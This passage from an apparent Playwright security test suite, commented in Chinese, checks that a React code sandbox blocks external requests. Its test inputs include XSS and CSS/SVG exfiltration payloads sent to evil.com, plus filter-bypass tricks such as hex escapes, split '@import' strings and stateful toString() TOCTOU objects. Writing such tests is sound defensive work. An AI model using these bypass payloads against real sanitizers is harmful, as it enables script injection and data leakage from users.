        afterReady: async (page) => {
          await page.waitForTimeout(80);
          domSnap = await page.frameLocator('#sandbox-frame').locator('#ih-host').evaluate((el) => {
            const a = el.querySelector('#bad-a');
            const rect = el.querySelector('#bad-rect');
            return {
              ping: a ? a.getAttribute('ping') : 'MISSING_A',
              fill: rect ? rect.getAttribute('fill') : 'MISSING_RECT',
              stroke: rect ? rect.getAttribute('stroke') : '',
              filter: rect ? rect.getAttribute('filter') : '',
              mask: rect ? rect.getAttribute('mask') : '',
              clipPath: rect ? rect.getAttribute('clip-path') : '',
            };
          });
        },
        settleMs: 120,
      });
      assert.equal(rIh.externalRequests.length, 0, `[${engineName}] innerHTML 注入外链应 0 外发`);
      assert.equal(domSnap?.ping, null, `[${engineName}] <a ping> 应被同步移除，实际 ${domSnap?.ping}`);
      for (const k of ['fill', 'stroke', 'filter', 'mask', 'clipPath']) {
        assert.equal(String(domSnap?.[k] || '').includes('evil.example'), false, `[${engineName}] SVG ${k} 不得残留外链: ${domSnap?.[k]}`);
      }
      const blockedCount = rIh.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(blockedCount >= 6, `[${engineName}] ping 与 5 项 SVG 外链属性均应触发 MEDIA_BLOCKED，实际 ${blockedCount}`);
    }
    pass(`[${engineName}] innerHTML <a ping> 与 SVG fill/stroke/filter/mask/clip-path 同步净化并告警`);

    // 3.13 R2-SEC #2(2): 嵌套括号 image-set(...) 栈式平衡括号扫描拦截（并保留合法 data: image-set）
    {
      const nestedImageSetSrc = `
import { useEffect, useRef } from 'react';
export default function NestedImageSet() {
  const bad1 = useRef(null);
  const bad2 = useRef(null);
  const good = useRef(null);
  useEffect(() => {
    if (bad1.current) {
      bad1.current.style.setProperty(
        'background-image',
        'image-set(url("data:image/gif;base64,R0lGODlhAQABAAAAACw=") 1x, "https://evil.example/a.png" 2x)',
      );
    }
    if (bad2.current) {
      bad2.current.style.backgroundImage =
        'image-set(linear-gradient(red,blue) 1x, "https://evil.example/b.png" 2x)';
    }
    if (good.current) {
      good.current.style.setProperty(
        'background-image',
        'image-set(url("data:image/gif;base64,R0lGODlhAQABAAAAACw=") 1x, "data:image/gif;base64,R0lGODlhAQABAAAAACw=" 2x)',
      );
    }
  }, []);
  return (
    <div>
      <div id="is-bad1" ref={bad1}>b1</div>
      <div id="is-bad2" ref={bad2}>b2</div>
      <div id="is-good" ref={good}>ok</div>
    </div>
  );
}`;
      let styles = null;
      const rIs = await runSandboxCase(browser, engineName, nestedImageSetSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          const f = page.frameLocator('#sandbox-frame');
          styles = {
            bad1: (await f.locator('#is-bad1').getAttribute('style')) || '',
            bad2: (await f.locator('#is-bad2').getAttribute('style')) || '',
            good: (await f.locator('#is-good').getAttribute('style')) || '',
          };
        },
        settleMs: 120,
      });
      assert.equal(rIs.externalRequests.length, 0, `[${engineName}] 嵌套 image-set 外链应 0 外发`);
      assert.equal(styles.bad1.includes('evil.example'), false, `[${engineName}] 嵌套 url()+外链 image-set 应被剥离: ${styles.bad1}`);
      assert.equal(styles.bad2.includes('evil.example'), false, `[${engineName}] 嵌套 linear-gradient()+外链 image-set 应被剥离: ${styles.bad2}`);
      const isBlocked = rIs.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.equal(isBlocked, 2, `[${engineName}] 仅 2 条恶意嵌套 image-set 命中 MEDIA_BLOCKED（合法 data: 不误报），实际 ${isBlocked}`);
    }
    pass(`[${engineName}] 嵌套括号 image-set(...) 栈式扫描精准拦截且合法 data: 零误报`);

    // 3.14 R2-SEC #2(3): <input type="image" src> 与 style.clipPath / fill / stroke / shapeOutside / offsetPath 拦截
    {
      const inputAndCssSrc = `
import { useEffect, useRef } from 'react';
export default function InputAndCss() {
  const hostRef = useRef(null);
  const boxRef = useRef(null);
  useEffect(() => {
    if (hostRef.current) {
      hostRef.current.innerHTML = '<input id="bad-inp-ih" type="image" src="https://evil.example/ih.png" />';
      const inp = document.createElement('input');
      inp.id = 'bad-inp-prop';
      inp.type = 'image';
      inp.src = 'https://evil.example/prop.png';
      inp.setAttribute('src', 'https://evil.example/attr.png');
      hostRef.current.appendChild(inp);
    }
    if (boxRef.current) {
      const s = boxRef.current.style;
      s.clipPath = 'url("https://evil.example/a.svg#c")';
      s.fill = 'url("https://evil.example/b.svg#f")';
      s.stroke = 'url("https://evil.example/c.svg#s")';
      s.shapeOutside = 'url("https://evil.example/d.png")';
      s.offsetPath = 'url("https://evil.example/e.svg#o")';
    }
  }, []);
  return (
    <div>
      <div id="inp-host" ref={hostRef} />
      <div id="clip-box" ref={boxRef}>clip</div>
    </div>
  );
}`;
      let snap = null;
      const rIc = await runSandboxCase(browser, engineName, inputAndCssSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          const f = page.frameLocator('#sandbox-frame');
          snap = {
            inpIhSrc: await f.locator('#bad-inp-ih').getAttribute('src'),
            inpPropSrc: await f.locator('#bad-inp-prop').getAttribute('src'),
            boxStyle: (await f.locator('#clip-box').getAttribute('style')) || '',
          };
        },
        settleMs: 120,
      });
      assert.equal(rIc.externalRequests.length, 0, `[${engineName}] <input type=image> 与 clipPath 等外链应 0 外发`);
      assert.equal(snap.inpIhSrc, null, `[${engineName}] innerHTML <input type=image src> 应被移除，实际 ${snap.inpIhSrc}`);
      assert.equal(snap.inpPropSrc, null, `[${engineName}] prop/setAttribute <input type=image src> 应被阻断，实际 ${snap.inpPropSrc}`);
      assert.equal(snap.boxStyle.includes('evil.example'), false, `[${engineName}] style.clipPath 等外链应被剥离: ${snap.boxStyle}`);
      const icBlocked = rIc.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(icBlocked >= 6, `[${engineName}] <input type=image> 与 clipPath/fill/stroke/shapeOutside/offsetPath 应命中 MEDIA_BLOCKED，实际 ${icBlocked}`);
    }
    pass(`[${engineName}] <input type="image" src> 与 style.clipPath/fill/stroke/shapeOutside/offsetPath 全拦截`);

    // 3.15 R3-SEC [重要-1]: 线性 CSS 词法扫描零 ReDoS（200 个 \\ 未闭合 url("/image-set(" 严格 < 100ms）
    {
      const redosSrc = `
import { useEffect, useRef } from 'react';
export default function CssRedosGuard() {
  const ref = useRef(null);
  useEffect(() => {
    const el = ref.current;
    if (!el) return;
    const bs = '\\\\'.repeat(200);
    const t0 = performance.now();
    el.style.setProperty('background-image', 'url("' + bs + 'x');
    el.style.backgroundImage = 'image-set("' + bs + 'x';
    const st = document.createElement('style');
    st.textContent = '.a{background:url("' + bs + 'x)} .b{background:image-set("' + bs + 'x)}';
    document.head.appendChild(st);
    const dt = performance.now() - t0;
    el.setAttribute('data-elapsed', String(dt));
  }, []);
  return <div id="redos-box" ref={ref}>redos</div>;
}`;
      let elapsedMs = Infinity;
      const rRedos = await runSandboxCase(browser, engineName, redosSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          elapsedMs = Number(await page.frameLocator('#sandbox-frame').locator('#redos-box').getAttribute('data-elapsed'));
        },
        settleMs: 120,
      });
      assert.ok(Number.isFinite(elapsedMs) && elapsedMs < 100, `[${engineName}] 200 个连续反斜杠未闭合 url/image-set 耗时必须 < 100ms，实际 ${elapsedMs}ms`);
      assert.equal(rRedos.externalRequests.length, 0, `[${engineName}] ReDoS 用例应 0 外联`);
      const redosBlocked = rRedos.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(redosBlocked >= 3, `[${engineName}] 未闭合畸形 url/image-set 应 fail-closed 拦截并上报 MEDIA_BLOCKED，实际 ${redosBlocked}`);
    }
    pass(`[${engineName}] 200 个 \\ 未闭合 url("/image-set(" 线性扫描零 ReDoS（< 100ms）且 fail-closed 拦截`);

    // 3.16 R3-SEC [重要-2]: 4 组转义边界 image-set(...) 绕过样本 + 函数名 hex 转义全拦截，合法 data:+type() 零误报
    {
      const escapeBypassSrc = `
import { useEffect, useRef } from 'react';
export default function ImageSetEscapeBypass() {
  const b1 = useRef(null);
  const b2 = useRef(null);
  const b3 = useRef(null);
  const b4 = useRef(null);
  const b5 = useRef(null);
  const okRef = useRef(null);
  useEffect(() => {
    b1.current.style.setProperty('background-image', 'image-set("data:x\\\\" )" 1x, "https://evil.com/leak" 2x)');
    b2.current.style.setProperty('background-image', 'image-set("data:x\\\\22 )" 1x, "https://evil.com/leak" 2x)');
    b3.current.style.setProperty('background-image', "image-set('data:x\\\\' )' 1x, 'https://evil.com/leak' 2x)");
    b4.current.style.setProperty('background-image', 'image-set(url(data:x\\\\29 ) 1x, "https://evil.com/leak" 2x)');
    b5.current.style.setProperty('background-image', '\\\\75 rl("https://evil.com/hex")');
    okRef.current.style.setProperty('background-image', 'image-set(url("data:image/gif;base64,R0lGODlhAQABAAAAACw=") 1x, type("image/gif"))');
  }, []);
  return (
    <div>
      <div id="es-b1" ref={b1}>1</div>
      <div id="es-b2" ref={b2}>2</div>
      <div id="es-b3" ref={b3}>3</div>
      <div id="es-b4" ref={b4}>4</div>
      <div id="es-b5" ref={b5}>5</div>
      <div id="es-ok" ref={okRef}>ok</div>
    </div>
  );
}`;
      let snaps = null;
      const rEsc = await runSandboxCase(browser, engineName, escapeBypassSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          const f = page.frameLocator('#sandbox-frame');
          snaps = {
            b1: (await f.locator('#es-b1').getAttribute('style')) || '',
            b2: (await f.locator('#es-b2').getAttribute('style')) || '',
            b3: (await f.locator('#es-b3').getAttribute('style')) || '',
            b4: (await f.locator('#es-b4').getAttribute('style')) || '',
            b5: (await f.locator('#es-b5').getAttribute('style')) || '',
          };
        },
        settleMs: 120,
      });
      assert.equal(rEsc.externalRequests.length, 0, `[${engineName}] 4 组转义绕过样本应 0 外联`);
      for (const [k, v] of Object.entries(snaps)) {
        assert.equal(v.includes('evil.com'), false, `[${engineName}] 样本 ${k} 不得残留外链域名: ${v}`);
      }
      const escBlocked = rEsc.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.equal(escBlocked, 5, `[${engineName}] 4 组 image-set 绕过 + 1 组 hex url 均应命中 MEDIA_BLOCKED（合法 type() 不误报），实际 ${escBlocked}`);
    }
    pass(`[${engineName}] 4 组 image-set 转义绕过样本 + hex 函数名全拦截，合法 data:+type() 零误报`);

    // 3.17 R3-SEC [建议-1]: new Audio / new FontFace / SVG marker-start|mid|end 同步拦截
    {
      const depthSrc = `
import { useEffect, useRef } from 'react';
export default function DepthDefense() {
  const hostRef = useRef(null);
  const infoRef = useRef(null);
  useEffect(() => {
    const a = new Audio('https://evil.example/a.mp3');
    let fontBlocked = false;
    try {
      new FontFace('EvilFont', 'url(https://evil.example/f.woff2)');
    } catch {
      fontBlocked = true;
    }
    if (hostRef.current) {
      hostRef.current.innerHTML =
        '<svg><path id="bad-mk" marker-start="url(https://evil.example/ms.svg#a)" marker-mid="url(https://evil.example/mm.svg#b)" marker-end="url(https://evil.example/me.svg#c)" /></svg>';
      const p = hostRef.current.querySelector('#bad-mk');
      if (p) {
        p.setAttribute('marker-end', 'url(https://evil.example/me2.svg#d)');
        p.style.markerEnd = 'url("https://evil.example/me3.svg#e")';
      }
    }
    if (infoRef.current) {
      infoRef.current.textContent = (a.getAttribute('src') || '') + '|' + String(fontBlocked);
    }
  }, []);
  return (
    <div>
      <div id="depth-host" ref={hostRef} />
      <div id="depth-info" ref={infoRef} />
    </div>
  );
}`;
      let depthSnap = null;
      const rDepth = await runSandboxCase(browser, engineName, depthSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          const f = page.frameLocator('#sandbox-frame');
          depthSnap = {
            info: await f.locator('#depth-info').textContent(),
            mkEnd: await f.locator('#bad-mk').getAttribute('marker-end'),
            mkStyle: (await f.locator('#bad-mk').getAttribute('style')) || '',
          };
        },
        settleMs: 120,
      });
      assert.equal(rDepth.externalRequests.length, 0, `[${engineName}] Audio/FontFace/marker-* 应 0 外联`);
      assert.equal(depthSnap.info, '|true', `[${engineName}] new Audio 应清空外链 src 且 new FontFace 应同步阻断: ${depthSnap.info}`);
      assert.equal(String(depthSnap.mkEnd || '').includes('evil.example'), false, `[${engineName}] SVG marker-end 不得残留外链: ${depthSnap.mkEnd}`);
      assert.equal(depthSnap.mkStyle.includes('evil.example'), false, `[${engineName}] style.markerEnd 不得残留外链: ${depthSnap.mkStyle}`);
      const dBlocked = rDepth.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(dBlocked >= 6, `[${engineName}] Audio/FontFace/marker-* 应命中 MEDIA_BLOCKED，实际 ${dBlocked}`);
    }
    pass(`[${engineName}] new Audio / new FontFace / SVG marker-start|mid|end 同步全拦截`);

    // 3.18 R3-SEC [重要-4]: 真实浏览器 DOMParser 实测 buildStaticSvgDataUrl 清洗 XSS 与非同源 data: 输出
    {
      const svgSanitizePath = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../../client/src/utils/svgSanitize.js');
      const svgSanitizeSrc = fs.readFileSync(svgSanitizePath, 'utf8')
        .replace(/export\s+function\s+/g, 'function ');
      const context = await browser.newContext();
      const page = await context.newPage();
      try {
        await page.setContent('<!DOCTYPE html><html><body></body></html>');
        const out = await page.evaluate((codeStr) => {
          const fn = new Function(`${codeStr}; return { sanitizeSvgMarkup, buildStaticSvgDataUrl };`);
          const { sanitizeSvgMarkup, buildStaticSvgDataUrl } = fn();
          const malicious = '<svg onload="alert(1)"><style>@\\69mport "https://evil.com/a.css"; .a{fill:\\75rl(https://evil.com/a.svg#x);background:im\\61ge-set("https://evil.com/a.png" 1x)}</style><style>:root{--a:"/*";background-image:url(https://evil.com/comment-swallow.png);--b:"*/"}</style><img xmlns="http://www.w3.org/1999/xhtml" src="https://evil.com/xhtml.png"/><script>fetch("https://evil.com")</script><foreignObject><iframe src="https://evil.com"></iframe></foreignObject><a href="javascript:alert(2)"><rect width="20" height="20" onclick="alert(3)" cursor="url(https://evil.com/c.cur), auto" marker="url(https://evil.com/m.svg#a)" style="background:im\\61ge-set(\'https://evil.com/b.png\' 1x)" fill="\\75rl(https://evil.com/x.svg#g)"/></a><image href="https://evil.com/p.png"/><set attributeName="href" to="javascript:alert(4)"/><set attributeName="fill" to="url(https://evil.com/leak.svg#p)" begin="0s"/><set attributeName="style" to="background:url(https://evil.com/leak.png)"/><animate attributeName="fill" values="url(https://evil.com/anim.svg#p)"/><circle cx="10" cy="10" r="8" fill="#4f46e5"/></svg>';
          const clean = sanitizeSvgMarkup(malicious);
          const dataUrl = buildStaticSvgDataUrl(malicious);
          const broken = buildStaticSvgDataUrl('<svg><script>alert(1)</svg>');
          const xhtmlRoot = buildStaticSvgDataUrl('<svg xmlns="http://www.w3.org/1999/xhtml"><input type="image" src="https://evil.com/x.png"/></svg>');
          const simpleNoXmlns = buildStaticSvgDataUrl('<svg width="24" height="24"><circle cx="12" cy="12" r="10"/></svg>');
          return { clean, dataUrl, broken, xhtmlRoot, simpleNoXmlns };
        }, svgSanitizeSrc);
        assert.equal(out.clean.ok, true, `[${engineName}] 含恶意节点的合法 XML SVG 应被清洗后保留安全图形`);
        assert.equal(out.dataUrl.startsWith('data:image/svg+xml;charset=utf-8,'), true, `[${engineName}] 必须输出非同源 data:image/svg+xml URL`);
        assert.equal(out.dataUrl.includes('blob:'), false);
        assert.equal(/<script|<img\b|onload|onclick|foreignObject|javascript:|evil\.com|<set\b|<animate\b/i.test(out.clean.svg), false, `[${engineName}] 清洗后 SVG 不得残留恶意标签/XHTML/注释吞噬外链/SMIL动画: ${out.clean.svg}`);
        assert.ok(out.clean.svg.includes('<circle'), `[${engineName}] 合法图形节点应保留`);
        assert.equal(out.broken, null, `[${engineName}] 畸形 XML <parsererror> 必须 fail-closed 返回 null`);
        assert.equal(out.xhtmlRoot, null, `[${engineName}] 非 SVG 命名空间根 <svg xmlns="http://www.w3.org/1999/xhtml"> 必须 fail-closed 返回 null`);
        assert.ok(out.simpleNoXmlns && out.simpleNoXmlns.includes(encodeURIComponent('http://www.w3.org/2000/svg')), `[${engineName}] 缺 xmlns 的合法 SVG 应自动补齐 xmlns`);
      } finally {
        await context.close();
      }
    }
    pass(`[${engineName}] buildStaticSvgDataUrl 清洗注释吞噬、XHTML 命名空间、cursor/marker 与 SMIL 动画`);

    // 3.19 R4-SEC [重要-2]: @import 空格替代 + 固定点多轮净化，消除 @imp@import;ort 与 u@import;rl(...) 拼接复活
    {
      const resurfaceSrc = `
import { useEffect, useRef } from 'react';
export default function CssResurfaceGuard() {
  const b1 = useRef(null);
  const b2 = useRef(null);
  const infoRef = useRef(null);
  useEffect(() => {
    const st = document.createElement('style');
    st.textContent = '@imp@import;ort "https://evil.com/x.css";';
    document.head.appendChild(st);
    b1.current.style.backgroundImage = 'u@import;rl("https://evil.com/x.png")';
    b2.current.style.setProperty('background-image', 'url@import;("https://evil.com/x2.png")');
    infoRef.current.textContent = JSON.stringify({
      styleText: st.textContent,
      b1Style: b1.current.getAttribute('style') || '',
      b2Style: b2.current.getAttribute('style') || '',
    });
  }, []);
  return (
    <div>
      <div id="rs-b1" ref={b1}>1</div>
      <div id="rs-b2" ref={b2}>2</div>
      <div id="rs-info" ref={infoRef} />
    </div>
  );
}`;
      let snap = null;
      const rRs = await runSandboxCase(browser, engineName, resurfaceSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          snap = JSON.parse((await page.frameLocator('#sandbox-frame').locator('#rs-info').textContent()) || '{}');
        },
        settleMs: 120,
      });
      assert.equal(rRs.externalRequests.length, 0, `[${engineName}] @import 拼接复活样本应 0 外联`);
      assert.equal(/@import/i.test(snap.styleText || ''), false, `[${engineName}] 净化后 <style> 不得复活 @import: ${snap.styleText}`);
      assert.equal(/url\s*\(/i.test(snap.b1Style || ''), false, `[${engineName}] u@import;rl 净化后不得复活 url(): ${snap.b1Style}`);
      assert.equal(String(snap.b2Style || '').includes('evil.com'), false, `[${engineName}] url@import;(...) 经固定点清理不得残留外链: ${snap.b2Style}`);
      const rsBlocked = rRs.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(rsBlocked >= 3, `[${engineName}] 3 条 @import 拼接复活样本均应触发 MEDIA_BLOCKED，实际 ${rsBlocked}`);
    }
    pass(`[${engineName}] @imp@import;ort 与 u@import;rl(...) 固定点多轮净化幂等且无复活外链`);

    // 3.20 R4-SEC [建议-1]: FontFace 非字符串对象、带状态 toString() TOCTOU 与 image-set(var(--u)) 拦截
    {
      const toctouSrc = `
import { useEffect, useRef } from 'react';
export default function ToctouAndVarGuard() {
  const hostRef = useRef(null);
  const outRef = useRef(null);
  useEffect(() => {
    let fontObjBlocked = false;
    try {
      new FontFace('ObjFont', { toString() { return 'url(https://evil.com/f.woff2)'; } });
    } catch {
      fontObjBlocked = true;
    }

    const makeToctou = (safeVal, evilVal) => {
      let n = 0;
      return { toString() { n += 1; return n === 1 ? safeVal : evilVal; } };
    };
    const img1 = document.createElement('img');
    img1.setAttribute('src', makeToctou('data:image/gif;base64,R0lGODlhAQABAAAAACw=', 'https://evil.com/attr-toctou.png'));
    const img2 = document.createElement('img');
    img2.src = makeToctou('data:image/gif;base64,R0lGODlhAQABAAAAACw=', 'https://evil.com/prop-toctou.png');
    const aud = new Audio(makeToctou('data:audio/wav;base64,UklGRg==', 'https://evil.com/audio-toctou.mp3'));
    hostRef.current.appendChild(img1);
    hostRef.current.appendChild(img2);

    const varBox = document.createElement('div');
    varBox.style.setProperty('--u', '"https://evil.com/var-leak.png"');
    varBox.style.setProperty('background-image', 'image-set(var(--u) 1x)');
    hostRef.current.appendChild(varBox);

    outRef.current.textContent = JSON.stringify({
      fontObjBlocked,
      img1Src: img1.getAttribute('src') || '',
      img2Src: img2.getAttribute('src') || '',
      audSrc: aud.getAttribute('src') || '',
      varStyle: varBox.getAttribute('style') || '',
    });
  }, []);
  return (
    <div>
      <div id="toctou-host" ref={hostRef} />
      <div id="toctou-out" ref={outRef} />
    </div>
  );
}`;
      let out = null;
      const rTc = await runSandboxCase(browser, engineName, toctouSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          out = JSON.parse((await page.frameLocator('#sandbox-frame').locator('#toctou-out').textContent()) || '{}');
        },
        settleMs: 120,
      });
      assert.equal(rTc.externalRequests.length, 0, `[${engineName}] FontFace对象/toString TOCTOU/image-set(var) 应 0 外联`);
      assert.equal(out.fontObjBlocked, true, `[${engineName}] FontFace 传入 { toString() } 对象必须被拦截`);
      assert.equal(out.img1Src.includes('evil.com'), false, `[${engineName}] setAttribute 须传固化字符串防 TOCTOU: ${out.img1Src}`);
      assert.equal(out.img2Src.includes('evil.com'), false, `[${engineName}] img.src 须传固化字符串防 TOCTOU: ${out.img2Src}`);
      assert.equal(out.audSrc.includes('evil.com'), false, `[${engineName}] new Audio 须传固化字符串防 TOCTOU: ${out.audSrc}`);
      assert.equal(out.varStyle.includes('image-set'), false, `[${engineName}] image-set(var(--u)) 应被剥离: ${out.varStyle}`);
      const tcBlocked = rTc.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(tcBlocked >= 2, `[${engineName}] FontFace 对象与 image-set(var(--u)) 均应触发 MEDIA_BLOCKED，实际 ${tcBlocked}`);
    }
    pass(`[${engineName}] FontFace 对象、带状态 toString() TOCTOU 与 image-set(var(--u)) 同步全拦截`);

    // 3.21 R5-SEC [重要-2 + 建议-3]: 全量 DOM/CSS 写入点字符串固化（style.append(obj)/after(obj)/textContent/nodeValue/data/Attr.textContent/el.style/CSSStyleSheet/appendData）
    {
      const r5DomCssSrc = `
import { useEffect, useRef } from 'react';
export default function R5AllEntrypoints() {
  const hostRef = useRef(null);
  const outRef = useRef(null);
  useEffect(() => {
    const makeToctou = (safeVal, evilVal) => {
      let n = 0;
      return { toString() { n += 1; return n === 1 ? safeVal : evilVal; } };
    };

    // 1. style.append(nonNodeObj) 与 style 子节点 after(nonNodeObj)
    const st1 = document.createElement('style');
    document.head.appendChild(st1);
    st1.append({ toString: () => 'body{background:url(https://evil.com/append-obj.png)}' });
    const seedTxt = document.createTextNode('.seed{color:red}');
    st1.appendChild(seedTxt);
    seedTxt.after({ toString: () => '.aft{background:url(https://evil.com/after-obj.png)}' });

    // 2. style.textContent / textNode.nodeValue / textNode.data 带状态 TOCTOU
    const st2 = document.createElement('style');
    document.head.appendChild(st2);
    st2.textContent = makeToctou('.ok1{color:red}', '@import "https://evil.com/tc.css";');
    const st3 = document.createElement('style');
    const tn3 = document.createTextNode('.init{}');
    st3.appendChild(tn3);
    document.head.appendChild(st3);
    tn3.nodeValue = makeToctou('.ok2{color:blue}', '.bad2{background:url(https://evil.com/nv.png)}');
    tn3.data = makeToctou('.ok3{color:green}', '.bad3{background:url(https://evil.com/data.png)}');

    // 3. Attr.textContent 带状态 TOCTOU 与 el.style = toctouObj
    const img = document.createElement('img');
    img.setAttribute('src', 'data:image/gif;base64,R0lGODlhAQABAAAAACw=');
    const srcAttr = img.getAttributeNode('src');
    if (srcAttr) {
      srcAttr.textContent = makeToctou('data:image/gif;base64,R0lGODlhAQABAAAAACw=', 'https://evil.com/attr-tc.png');
    }
    const styledDiv = document.createElement('div');
    styledDiv.style = makeToctou('color: red;', 'background-image: url(https://evil.com/el-style.png);');
    hostRef.current.appendChild(img);
    hostRef.current.appendChild(styledDiv);

    // 4. CSSStyleSheet.insertRule / replaceSync / replace 带状态 TOCTOU
    const sheet = new CSSStyleSheet();
    sheet.insertRule(makeToctou('.ir{color:red}', '.ir{background:url(https://evil.com/ir.png)}'));
    sheet.replaceSync(makeToctou('.rs{color:blue}', '.rs{background:url(https://evil.com/rs.png)}'));
    const sheet2 = new CSSStyleSheet();
    Promise.resolve(sheet2.replace(makeToctou('.rp{color:green}', '.rp{background:url(https://evil.com/rp.png)}'))).catch(() => {});

    // 5. CharacterData.appendData 分片拼接注入
    const stSplit = document.createElement('style');
    const tnSplit = document.createTextNode('.sp{background:u');
    stSplit.appendChild(tnSplit);
    document.head.appendChild(stSplit);
    tnSplit.appendData('rl("https://evil.com/split.png")}');

    const dumpSheet = (sh) => Array.from(sh.cssRules || []).map((r) => r.cssText).join(' ');
    setTimeout(() => {
      outRef.current.textContent = JSON.stringify({
        st1: st1.textContent,
        st2: st2.textContent,
        st3: st3.textContent,
        stSplit: stSplit.textContent,
        imgSrc: img.getAttribute('src') || '',
        divStyle: styledDiv.getAttribute('style') || '',
        sheet1: dumpSheet(sheet),
        sheet2: dumpSheet(sheet2),
      });
    }, 30);
  }, []);
  return (
    <div>
      <div id="r5-host" ref={hostRef} />
      <div id="r5-out" ref={outRef} />
    </div>
  );
}`;
      let snap = null;
      const r5 = await runSandboxCase(browser, engineName, r5DomCssSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(100);
          snap = JSON.parse((await page.frameLocator('#sandbox-frame').locator('#r5-out').textContent()) || '{}');
        },
        settleMs: 120,
      });
      assert.equal(r5.externalRequests.length, 0, `[${engineName}] R5 全入口 TOCTOU/非Node/分片拼接应 0 外联`);
      for (const [k, v] of Object.entries(snap)) {
        assert.equal(String(v || '').includes('evil.com'), false, `[${engineName}] 入口 ${k} 不得残留外链域名: ${v}`);
      }
      const r5Blocked = r5.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(r5Blocked >= 3, `[${engineName}] style.append(obj)/after(obj)/appendData 分片拼接均应触发 MEDIA_BLOCKED，实际 ${r5Blocked}`);
    }
    pass(`[${engineName}] 全量 DOM/CSS 写入入口（append/after 非Node、TOCTOU、CSSStyleSheet、appendData 分片）同步全拦截`);

    // 3.22 R6-SEC [重要 1 + 重要 2]: <style> innerHTML/insertAdjacentHTML/setHTMLUnsafe/insertAdjacentText/innerText、双 Text 节点单点拼接、Range.insertNode、CSSFontFaceRule/CSSKeyframeRule 与 SVG cursor/marker 全拦截
    {
      const r6Src = `
import { useEffect, useRef } from 'react';
export default function R6AllGaps() {
  const hostRef = useRef(null);
  const outRef = useRef(null);
  useEffect(() => {
    const stIh = document.createElement('style');
    document.head.appendChild(stIh);
    stIh.innerHTML = 'body{background:url(https://evil.com/ih.png)}';

    const stIah = document.createElement('style');
    document.head.appendChild(stIah);
    stIah.insertAdjacentHTML('beforeend', '@import "https://evil.com/iah.css";');

    const stShu = document.createElement('style');
    document.head.appendChild(stShu);
    if (typeof stShu.setHTMLUnsafe === 'function') {
      stShu.setHTMLUnsafe('body{background:url(https://evil.com/shu.png)}');
    }

    const stIat = document.createElement('style');
    document.head.appendChild(stIat);
    stIat.insertAdjacentText('beforeend', '@import "https://evil.com/iat.css";');

    const stIt = document.createElement('style');
    document.head.appendChild(stIt);
    stIt.innerText = 'body{background:url(https://evil.com/it.png)}';

    // 双 Text 节点单点覆写跨片拼接
    const stCross = document.createElement('style');
    const t1 = document.createTextNode('.c{background:ur');
    const t2 = document.createTextNode('x');
    stCross.appendChild(t1);
    stCross.appendChild(t2);
    document.head.appendChild(stCross);
    t2.data = 'l(https://evil.com/cross.png)}';

    // Range.insertNode 向 <style> 插入拼接片段
    const stRange = document.createElement('style');
    const rt1 = document.createTextNode('.rg{background:u');
    stRange.appendChild(rt1);
    document.head.appendChild(stRange);
    const range = document.createRange();
    range.setStart(stRange, stRange.childNodes.length);
    range.collapse(true);
    range.insertNode(document.createTextNode('rl(https://evil.com/range.png)}'));

    // CSSFontFaceRule.style.src 与 CSSKeyframeRule.style.backgroundImage
    const ruleSheet = new CSSStyleSheet();
    ruleSheet.insertRule('@font-face { font-family: R6Font; }');
    const ffRule = ruleSheet.cssRules[0];
    if (ffRule && ffRule.style) {
      ffRule.style.src = 'url(https://evil.com/ff.woff2)';
    }
    ruleSheet.insertRule('@keyframes r6kf { from { color: red; } }');
    const kfContainer = ruleSheet.cssRules[1];
    const kfRule = kfContainer && kfContainer.cssRules ? kfContainer.cssRules[0] : null;
    if (kfRule && kfRule.style) {
      kfRule.style.backgroundImage = 'url(https://evil.com/kf.png)';
    }

    // SVG cursor 与 marker 属性（innerHTML + setAttribute）
    hostRef.current.innerHTML =
      '<svg><rect id="r6-cur" cursor="url(https://evil.com/c.cur), auto"/><path id="r6-mk" marker="url(https://evil.com/m.svg#a)"/></svg>';
    const curEl = hostRef.current.querySelector('#r6-cur');
    const mkEl = hostRef.current.querySelector('#r6-mk');
    if (curEl) curEl.setAttribute('cursor', 'url(https://evil.com/c2.cur), auto');
    if (mkEl) mkEl.setAttribute('marker', 'url(https://evil.com/m2.svg#b)');

    outRef.current.textContent = JSON.stringify({
      stIh: stIh.textContent,
      stIah: stIah.textContent,
      stShu: stShu.textContent,
      stIat: stIat.textContent,
      stIt: stIt.textContent,
      stCross: stCross.textContent,
      stRange: stRange.textContent,
      ffCss: ffRule ? ffRule.cssText : '',
      kfCss: kfRule ? kfRule.cssText : '',
      curAttr: curEl ? (curEl.getAttribute('cursor') || '') : '',
      mkAttr: mkEl ? (mkEl.getAttribute('marker') || '') : '',
    });
  }, []);
  return (
    <div>
      <div id="r6-host" ref={hostRef} />
      <div id="r6-out" ref={outRef} />
    </div>
  );
}`;
      let snap = null;
      const r6 = await runSandboxCase(browser, engineName, r6Src, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          snap = JSON.parse((await page.frameLocator('#sandbox-frame').locator('#r6-out').textContent()) || '{}');
        },
        settleMs: 120,
      });
      assert.equal(r6.externalRequests.length, 0, `[${engineName}] R6 全部新入口应 0 外联: ${JSON.stringify(r6.externalRequests)}`);
      for (const [k, v] of Object.entries(snap)) {
